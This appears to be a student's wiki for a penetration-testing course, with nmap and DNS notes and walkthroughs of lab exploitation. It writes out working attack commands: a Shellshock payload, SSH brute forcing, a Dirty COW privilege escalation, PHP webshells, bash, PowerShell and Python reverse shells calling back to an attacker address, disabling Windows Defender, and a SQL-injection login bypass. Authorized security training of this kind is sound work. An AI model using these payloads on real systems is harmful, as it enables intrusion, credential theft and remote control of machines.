Welcome to the SEC-335 wiki!

# SEC-335 Notes

Definition of Pen testing - defined as a legal and authorized attempt to locate and successfully exploit computer systems for the purpose of making those systems more secure

## Types of Security Assessments
* Vulnerability scanning/assessment
* Identifies potential vulnerabilities
* Identify and fix potential vulnerabilities
* Penetration testing
* Identifies and exploits vulnerabilities to verify 
* Identify and fix proven vulnerabilities
* Not trying to evade detection 
* Red teaming
* Attempts to emulate a specific adversary/threats

## Transparent vs Opaque Box Testing

### Transparent Box
* AKA white box, open box
* Testers have knowledge of target systems/networks
* Work with and/or get documentation from system administrators 

### Opaque Box
* AKA black box, closed box
* Tests have no knowledge of target systems/networks 
* Simulate what an attacker would do

## Phases of Pen Testing

### Reconnaissance
* Identify potential targets
* No integration with environment yet!	

### Scanning
* Scan for live hosts (web applications, databases, etc.)
* Identify potential vulnerabilities (misconfigurations, missing patches, password spraying)

### Exploitation
* Attempt to exploit vulnerabilities found in scanning phase

### Post-exploitation and maintaining access
* Maintain persistence, pivot, escalate privileges

### Reporting
* Difference between attackers and testers!

# Reconnaissance

### Active vs passive recon
* Passive - open-source intelligence (OSINT), publicly available information 
* Active - interacting directly with the target - Need permission if going beyond public access

### Goals of recon
* Network information 
* Systems
* Web applications
* Security tools
* People
* partners

# Active Recon/Scanning
## Scanning goals
### Looking for specific systems and applications to target
* Finding live hosts 
    * ICMP and/or TCP/UDP network scans
* Finding open ports on live hosts
    * TCP/UDP port scans
* Gather information about firewalls and IDS/IPS
    * Examining results and output from scanning tools

### Finding Live Hosts
* ICMP - internet control messaging protocol 
    * Layer 4 - carried over IP at layer 3
    * Health and maintenance protocol
    * Not intended to carry user data, just system messages
* Ping is the most directly used ICMP command

# Ping Sweep
### Scanning method using ICMP to look for live shots across entire networks
* Pros 
    * Simple and can be an effective first pass to enumerate live hosts
* Cons
    * Noisy and can be obvious to system defenders
    * Many network security devices block ICMP
    * Not all systems respond to an echo request 

# TCP/UDP Scanning

### How do you find live hosts if ICMP is blocked? - TCP or UDP!
* Pros
    * Can be more reliable and may be less noisy if you target specific well known TCP/UDP ports
* Cons
    * Can be slow, especially if you are testing a lot of TCP/UDP ports

NMAP is the most widely used tool

# NMAP
### Nmap can potentially determine
    * The computers that are active on the target network
    * Listening ports
    * What service is running on those ports
    * system
    * User credentials

## NMAP default scan
### Nmap does discovery with
    * An ICMP echo request
    * A tcp syn packet to port 443
    * A tcp ack packet to port 80
    * And an ICMP timestamp request
* Then performs a 1000 port scan
    * Nmap has an option to do host discovery without a fill port scan
        * -sn will only send pings and a few tcp packets to try and determine if a host is available
* -sS Syn Scan
* -T3 Normal timing
* Standard output (to monitor)
* Simple port mapping to a list of services
    * Nmap-services

# NMAP SYN Scan

### -sS SYN Scan
* Default scan option used when no scan option is defined 
* Can be intentionally initiated when the -sS option is set
* This scan initiates a TCP connection with the target but never completes the three-way handshake
* Aka SYN scan: it sends a SYN but does not send the final ACK

# NMAP TCP Connect

### -sT TCP Connect Scan
* The tcp connect scan can often be used to gather more information about the target than the stealth scan as a full tcp connection is made with the targeted host 
* Completes the 3-way handshake 

# NMAP UDP Scan

### -sU UDP Scan (you need to be root)
* Unlike scanning tcp ports, udp scans except to receive replies back from systems that have the tested ports closed 
* If the packet sent elicits a response from the target, the port being probed is open
* If no response is received, then the port could be open or could be filtered by a device like a firewall
* Closed udp ports can be identity by an icmp response with a type 3 and code 3 response (port unreachable)
* Ports that are confirmed to be filtered will have an icmp response of type 3 with codes of 1,2,9,10, or 13, indicating various unreachable errors

# Host Discovery
### One liner to ping ip's in the range of 10.0.5.2 - 10.0.5.50 
for ip in $(seq 2..50); do

ping -c  1  "10.0.5.${ip}" | grep "64 bytes from" | grep -o -E "10.0.5.${ip}; done

### One liner that uses fping to scan ips's 10.0.5.2-50
sudo fping -g -a 10.0.5.2 10.0.5.50 2> /dev/null

### One liner that uses nmap -sn to scan 10.0.5.21
sudo nmap -sn 10.0.5.21

# Nmap Commands
This command scans the specified port on the target IP address to check if they are open, closed, or filtered. It helps identify which services are running on specific ports of a remote system.
* sudo nmap -p (port) (ip addr)

This command scans the specified port on the target IP address and attempts to detect the version of the service running on each open port. The -sV flag enables version detection, which helps identify the software and version running on the port.
* sudo nmap -sV -p (port) (ip addr)

This command performs a scan on the specified port of the target IP address and the flag -A enables OS detection, version detection, script scanning, and traceroute.
* sudo nmap -A -p (port) (ip addr)

This command scans a range of ports on the target IP address.
* sudo nmap -p (port)-(port) (ip addr)

This command scans a range of ports on the target IP address, skipping the host discovery phase and attempting to detect the versions of services running on the open ports. The -Pn flag tells Nmap not to check if the host is alive, the -p (port)-(port) specifies the range of ports to scan, and the -sV flag enables version detection to identify the software and version running on each open port.
* sudo nmap -Pn -p (port)-(port) -sV (ip addr)

This command performs an aggressive scan on the specified ports of the target IP address. It skips the host discovery process with the -Pn flag, scans the listed ports with the -p flag, and uses the -A flag to enable OS detection, version detection, script scanning, and traceroute.
* sudo nmap -A -Pn -p (port),(port),(port),(port) (ip addr)

# DNS Enumeration Commands
This command looks for the hostname associated with the ip address by asking the DNS server.
* nslookup (ip) (dns server)

This command looks up DNS servers and puts them into a text file.
* sudo nmap -Pn -p 53 --open 10.0.5.0/24 -oG dns-servers2.txt    

This command uses reverse DNS lookups to list hosts and it shows the resolved names and IP info.
* sudo nmap -sL --dns-servers 10.0.5.1 10.0.5.0/24 | awk -F 'for ' '/Nmap scan report/{print $2}'

# Exploiting Cupcake
## How to determine versions
I determined the versions of the two services exposed by cupcake by using -sV in my script to output the version of the services. I found the OS's and releases on https://unix.stackexchange.com/questions/121001/how-to-upgrade-apache-2-2-15-to-2-4-4-in-centos and https://github.com/dev-sec/ssh-baseline/issues/125. 

## Parsing nmap result using nmaptocsv
Using nmaptcsv i was able to take the results of my nmap scan and put them into an easily readable table. After running the command nmaptocsv -i 'name_of_file' -d ",", I copied the output and pasted it into a google sheet, then I clicked the clipboard button and selected "split text to columns."

## Techniques used to invoke remote code execution
To invoke remote code execution I used the Shellshock vulnerability. This is a bug in bash that lets you run commands by exploiting how bash handles environment variables. The commands I used looked like this "curl -H 'User-Agent: () { :; }; echo ; /bin/cat /etc/passwd' bash -s :'' http://10.0.5.28/cgi-bin/status."

### What happens when this is run:
1. I send an HTTP request with a malicious User-Agent header
2. The web server converts it to an environment variable: HTTP_USER_AGENT='() { :; }; echo ; /bin/cat /etc/passwd'
3. The web server runs the CGI script using Bash
4. Bash sees () { and creates a function
5. Bug triggers: Bash continues and executes /bin/cat /etc/passwd
6. The output is sent back to me in the HTTP response

## How to generate a list of passwords and use ssh to bruteforce
To generte a list of passwords I used the command "zcat /usr/share/wordlists/rockyou.txt.gz | grep -i "searchterm" > passwords.txt" where searchterm is the name of the user I was going after. Then I used Hydra to learn the password to the cupcake system using "hydra -l (username) -P passwords.txt 10.0.5.28 ssh." Then once I knew the password, I used SSH to gain access to the cupcake machine.

## How to transfer files using python and wget
I used wget to transfer the c file from my Linux to the cupcake machine. The command "searchsploit -m (name of c file)" was run so that I could identify what file would be modified once the c file is ran on the cupcake machine. Then I ran "python3 -m http.server (port number of choice)." This command runs an http server on the directory you are in on your machine, this will allowed me to move the c file from my machine to the cupcake machine. Then I created my own directory on the cupcake machine, and I ran "wget http://(my ip):(port number created)/(c file)." This moved the c file over to the cupcake machine and into my created directory. 

## Compiling and running a privilege escalation exploit 
I ran "gcc (c file) -o cow -lpthread -lcrypt" which changes the c file into an executable file named cow. Because people had already created cow and ran it, i had to use "nano /tmp/passwd.bak" to change the name of the bak file to passwd2.bak so that cow would run properly. After changing that I run cow with "./cow" and it created a root user and allows you to set a password for the account. Then I used "su - (root username)" and the password I just created to get privileged access on the machine.

# Exploiting Pippin
## New Commands
* ftp 10.0.5.x
ftp stands for file transfer protocol, it allows files to be transferred between an client and a server.

* put "name of file"
This command is used to put a file into the ftp server in whatever directory you are in.

* curl http://10.0.5.x/backdoor.php?cmd=cat+/etc/passwd
The backdoor php allowed me to run commands from a web browser or within the terminal. After the "cmd" in the command you can put any regular command, and spaces are filled with "+".

# Weevely
### Commands
* sudo weevely generate (password) (*.php)
This command generates a php agent, it gives it a name and a password. 

* sudo weevely http://10.0.5.x/upload/*.php (password)
This command is what starts a weevely session. This one was run after adding the weevely php agent I created to the Pippin server. 

### How to run weevely
If you just run weevely it will give you a list of the different commands you can use with it. In this list it shows you how to create a new php agent, which is what I used during assignment 8.1. It also tells you how to run weevely in a terminal to start a session, which I also used in 8.1. 

# Reverse Shells
### Creating a reverse shell for Pippin
1. start a nc session

`nc -nlvp 4449`

2. use ftp to add a php agent to Pippin, i created a php agent called simple.php on my machine

`ftp 10.0.5.25`

`put simple.php`

3. run the curl command

`curl -G "http://10.0.5.25/upload/simple.php" \
--data-urlencode "cmd=/bin/bash -c '/bin/bash -i >& /dev/tcp/10.0.17.32/4449 0>&1'"`

4. Go back to the terminal where your nc session is and check to make sure the connection was established. You should be able to run commands like "whoami" from there now.

## How to Disable Windows Defender
1. Open Windows Security
2. Click on Virus and Threat Protection
3. Click on Manage Settings
4. Turn of Real-time Protection

## Windows PowerShell Reverse Shell
This explains how to create a PowerShell reverse shell that is accessible on Kali.

1. Start a nc session on your kali machine

`nc -nlvp 4449`

2. Run this PowerShell command in the cmd on your Windows machine, replace ATTACKERIP and ATTACKERPORT with your kali machine IP and the nc session port

`powershell -c "$client = New-Object System.Net.Sockets.TCPClient('ATTACKERIP',ATTACKERPORT); $stream = $client.GetStream();[byte[]]$bytes = 0..65535\|%{0}; while(($i = $stream.Read($bytes, 0, $bytes.length)) -ne 0){;$data= (New-Object -TypeName System.Text.ASCIIENcoding).GetString($bytes,0,$i);$sendback = (iex $data 2>&1 \| Out-String);$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"`

3. Go back to your kali machine and check that the session began successfully. You should now be able to run PowerShell commands from your kali machine through that nc session. 

## Python3 Command to start an nc session for rocky linux machine
1. Start a nc session on your kali machine

`nc -nlvp 4449`

2. Run this python command to start the connection

`python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.17.32",4449));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call("/bin/bash",shell=True)'`

3. Go back to the nc session to check and make sure it successfully connected. 

4. Run this command to display the proper prompt if it is missing

`python3 -c 'import pty; pty.spwan("/bin/bash")'`

# Reflections 
### Activity 2.1
In this lab I struggled to get the one liner commands to work properly. I was unsure what to actually use grep for at first in the first command, but it was used to display only the IP's in the output. Also, when I was trying to write out the bash script file to run nmap -sn I had a hard time because it had been a long time since I had written a script, so I did not really remember what to write. The script I used runs the nmap command and uses grep to see if the host is up, and then if that parameter is fulfilled it displays the IP. Another thing to remember is when you open a file in the command prompt to edit, make sure you use sudo nano "filename" or you will not be able to save the changes you make.

### Port Scanning 2
During this lab I had one problem. When I was trying to run the nmap command to scan the ports 1-6000 after enabling printer and file sharing it wouldn't show the 3 other open ports. It turns out that my VM's network profile is set to public rather than private, so I had to change the printer and file sharing settings for the public section not the private section. This lab taught me how to use flags for nmap that I do not have experience with, like -A and -Pn. 

### Activity 3.1
In this lab I ran into some issues that were out of my control. The DNS server was not connected to any IPs I tried to use the nslookup command. This unfortunately led to me being unable to complete some of the deliverables. I was still able to get my DNS resolver script to run in a successful way, it unfortunately just did not work for this assignment because the DNS server is not set up right. I did successfully get the zone transfer part to work. 

### Activity 4.1
In this lab I used different commands to try to exploit the cupcake machine. The biggest issue I ran into while doing this lab was trying to gain root access on the cupcake machine. I could not figure out how to get my cow file to run, but it turns out it was because the machine had not been restored after other people had used it. I ended up opening the /tmp/passwd.bak file and changing the name of the file, this allowed me to run ./cow and create a user and password so I could gain root access on the system. 

### Lab 5.1
In this lab I did not run into many issues. One issue I had was looking for the hidden directory using dirb, the problem was I was using http://10.0.x.x/bios when i should have just been using http://10.0.x.x/. I also struggled and was unable to find samwise's ssh password. I could not find Peregrin's password for httpd either. 

### Lab 6.1
In this lab I did not run into any trouble. All of the commands worked correctly, it just took a long time since I had to use rockyou.txt as the wordlist for both hashcat and JtR. I think that using generated passwords and keeping them in a password manger is very important because there are so many kinds of leaked passwords that are easily findable. Its important to have very unique, hard to crack passwords.

### Lab 7.1
In this lab I ran into one issue when I was trying to run the curl command to create the bash script file. When creating a file using the curl and a backdoor php you have to put the part of the command after curl in quotation marks. One mistake made by Pippin's administrator is having an open ftp port that is easily accessible. This allows someone to access important files on Pippin's system, like the php file I used to find the peregrin.took accounts password. I could then easily start an ssh session to that system. I was able to relatively easily crack the password for Pippin as well because it is very simple. Making the password harder to guess is important because it makes it harder to crack. 

### Assignment 8.1
During this assignment I ran into some issues with figuring out how to get the first curl command to run so I could dump the passwd file. I ended up running the command with the php file I created in the webshells 7.1 assignment, rather than the simple-backdoor.php and that worked. I used weevely to create my own php agent, which I then added to the Pippin server via ftp. I then started a weevely session and I was able to dump the passwd file with that.

### Assignment 8.2
During this assignment I did not run into any serious issues. The command I used for the Pippin reverse shell was a bit different then what was suggested. The command I used sends the full reverse shell command directly in the URL, so everything happens in one request rather than creating a separate file that would have to be run separately. Here is a breakdown of the python command I used for the last deliverable:
* **import socket,subprocess,os**: this imports the libraries that are needed, socket for network connections, subprocess to run shell commands, and os to manipulate file descriptors.
* **s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)**: this creates a TCP socket, AF_INET means IPv4 and SOCK_STREAM means TCP
* **s.connect(("10.0.17.32",4449))**: this connects that socket back to my Kali machine on port 4449
* **os.dup2(s.fileno(),0) os.dup2(s.fileno(),1) os.dup2(s.fileno(),2)**: this redirects the three standard streams which are 0, 1, and 2. 0 is stdin, 1 is stdout, and 2 is stderr, all three of these get pointed to the socket so that everything that is typed in nc gets sent as input, and all the output comes back to me.
* **subprocess.call("/bin/bash",shell=True)**: this spawns a bash shell using the OS to launch it, and because the previous lines already redirected all input and output to the socket, the shell appears in my Kali nc terminal instead of on the target machine.

### Lab 9.2
This lab was exploiting gloin.shire.org. To find the IP address for gloin I used the command `nslookup gloin.shire.org 10.0.5.22`. To find the open ports I used `nmap 10.0.5.31`. 

I then went to https://10.0.5.31 and it took me to a login page. I bypassed this login page using the sql injection `' OR 1=1 --`. This bypasses the login by using ' to close the username field early, sets a condition using OR so that it sees 1=1 which is always true, and comments out the password check entirely using --, tricking the database into granting access without valid credentials. This took me to a page the looked like a submission page for an entrance exam. 

I then used `searchsploit Entrance Exam` to see if there were any exploits associated with that keyword, there were four results. I used `searchsploit -m (filename).txt` to copy the files to my current directory. I used the cat command to look through them all to see which one would work to find the root user and password. I ended up using the one called "'Multiple' SQL injection", I copied the command provided and pasted it into my browser. It displayed the user and the hash for the password. 

Next I used hashcat and rockyou.txt to crack the hashed password I found. 
`sudo hashcat -m 0 -a 0 hash.txt rockyou.txt`

The -m 0 -a 0 lets hashcat know that the hash is MD5 and sets the attack mode, in this case its a dictionary attack so it goes through every word in the rockyou.txt file and tries it till it finds a match. 

It successfully cracked the hash and I got the password for the root user. I used `ssh administrator@10.0.5.31` to access the gloin system.

To find the user flag I used `cd /Users` and `ls` to see the users on the gloin system. I went to the gloin user and saw the file user-flag.txt, and using the cat command I saw the flag. To find the root flag I went back to the Administrator user and under there I found a file called root-flag.txt, so I used the cat command to see the flag.
